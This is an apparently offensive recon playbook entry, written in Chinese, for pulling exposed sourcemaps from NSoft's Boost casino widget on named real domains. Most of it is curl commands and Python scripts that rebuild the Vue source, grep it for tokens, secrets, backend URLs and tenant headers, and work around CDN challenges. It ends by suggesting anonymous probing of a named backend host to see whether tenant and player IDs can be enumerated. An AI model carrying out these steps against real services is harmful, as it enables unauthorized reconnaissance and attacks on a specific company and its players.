# NSoft Boost 白标 casino widget 前端 sourcemap 匿名下载 → sourcesContent 完整 Vue 源码还原

同族条目：`nsoft-seven-7platform-sourcemap-sourcescontent-anon-dump`（NSoft SEVEN 大厅侧固定名 `/js/app.js.map`，AngularJS，1 个源文件 777K 字符）。
本条是 **Boost widget** 侧：文件名带 hash（`/js/app.<hash>.js.map`）、Vue3 多模块（63 源文件）、双 CDN 托管、泄露后端 baseURL 与租户头族。

## 0) 前置
- 目标为 NSoft 白标博彩平台的 Boost widget 宿主域：`casino-boost.<tenant>.7platform.net`（Netlify）、`casino-boost.nsoft.app`（Cloudflare）。同一构建双域发布。
- 前端 Vue3 + webpack，产物 `/js/app.<hash>.js`，尾部带 `//# sourceMappingURL=app.<hash>.js.map`。
- 纯静态、零 Cookie / 零 Token / 零签名，只读 GET；单文件约 165KB，远小于 2MB，可整份下载。
- 执行机有系统代理且走直连时加 `--noproxy '*'`，否则体积/状态码可能被改写；默认 curl UA 可能吃质询，带浏览器 UA。

## 1) 先取真实 hash（不要写死）

```bash
curl -sS -A "$ARTEX_UA" --noproxy '*' https://casino-boost.7platform.net/ \
  | grep -oE '/js/app\.[A-Za-z0-9]+\.js' | sort -u
# 交叉确认：主 JS 尾部应有 //# sourceMappingURL=app.<hash>.js.map
curl -sS -A "$ARTEX_UA" --noproxy '*' https://casino-boost.7platform.net/js/app.<hash>.js | tail -c 200
```

## 2) 主判据：匿名取 map

```bash
curl -sS -A "$ARTEX_UA" --noproxy '*' -o boost.map -D h.txt \
  -w 'code=%{http_code} bytes=%{size_download} type=%{content_type}\n' \
  https://casino-boost.7platform.net/js/app.<hash>.js.map
head -5 h.txt
```

命中形态（实测）：
- Netlify 侧：`HTTP/2 200`、`content-type: application/octet-stream`、`content-length 165038`、`server: Netlify`
- Cloudflare 侧：`HTTP/2 200`、`content-type: application/json`、`165113B`、`cf-cache-status: DYNAMIC`

## 3) 离线解析判据（只有 mappings 不算源码泄露）

```bash
python3 - <<'EOF'
import json
d = json.load(open('boost.map'))
print('version', d.get('version'), 'file', d.get('file'), 'sources', len(d.get('sources', [])))
sc = d.get('sourcesContent') or []
print('sourcesContent entries', len(sc), 'total chars', sum(len(x or '') for x in sc))
print(d.get('sources', [])[:10])
EOF
```

判据：`version=3`、`sources>=1`、`sourcesContent` 条目数与 `sources` 一致、合计 10 万级字符 ⇒ 完整未压缩源码泄露。
实测：`sources=63`，`sourcesContent` 63 条，合计 95967 / 96016 字符。

## 4) 还原源码树并榨取

```bash
python3 - <<'EOF'
import json, os, re
d = json.load(open('boost.map'))
for name, body in zip(d['sources'], d.get('sourcesContent') or []):
    if not body: continue
    p = os.path.join('src_out', re.sub(r'^(\.\./|/|webpack://[^/]*/)+', '', name))
    os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, 'w', encoding='utf-8').write(body)
print('done')
EOF

grep -rEn 'baseURL|baseUrl|https?://[A-Za-z0-9._-]+' src_out | sort -u | head -40
grep -rEn 'x-nsft-|tenant|profile|authorization|api[_-]?key|secret|token' src_out | head -40
```

本条目实测从 `src/api/http.js` / `src/api/data.js` / `src/store/actions.js` 中直接读出：

- 后端基址：`baseURL: "https://casino-boost.de-3.nsoft.cloud"`
- 身份/租户头族：`x-nsft-tenant-id`、`x-nsft-profile-id`、`x-nsft-ext-profile-id`、`x-request-id`、`authorization`
- 路径模板：`feed/${tenantId}/settings`、`feed/${tenantId}/top-wins`、`profiles/${playerId}`、`quests/active|inventory|rewards`、`tournaments/.../leaderboard`

## 5) 双域交叉印证 + 阴性对照

```bash
# 另一 CDN 上的同一构建（hash 可能不同，先从该域首页取）
curl -sS -A "$ARTEX_UA" --noproxy '*' -o /dev/null -D - -w '%{http_code} %{size_download}\n' \
  https://casino-boost.nsoft.app/js/app.<另一hash>.js.map
# 阴性：随机 hash 应为 404/空，排除 catch-all 回落
curl -sS -A "$ARTEX_UA" --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  https://casino-boost.7platform.net/js/app.zzq<rand>.js.map
```

两套完全不同 CDN 同时 200 ⇒ 构建管线默认发布 sourcemap，不是单实例误配。

## 6) 常见失败原因

| 现象 | 原因 |
|---|---|
| 404 | 构建已关 sourcemap，或 hash 已过期（发版换 hash）；先从首页/主 JS 尾部 `sourceMappingURL=` 取真实文件名 |
| 200 但 `sourcesContent` 为空/缺失 | 只发布 mappings，仅能做行列映射，无源码 |
| 403 / JS 挑战页 | CDN UA/Referer 策略，带浏览器 UA + `Referer: https://<host>/` 重试 |
| content-length 明显偏小 | 命中旧构建或缓存版本，换域/加缓存穿透参数重取 |
| 代理下 502/超时/体积异常 | 系统代理改写，加 `--noproxy '*'` 直连 |

## 7) 价值定位与下游

low：不直接给凭据。但拿到 baseURL + 头族 + 全部路径模板后，前端逆向成本归零，可直接对 `casino-boost.de-3.nsoft.cloud` 按源码里的只读路径做匿名/低权探测（租户 id、玩家 id 是否可枚举，头是否被后端真校验，需单独验证，不要假设成立）。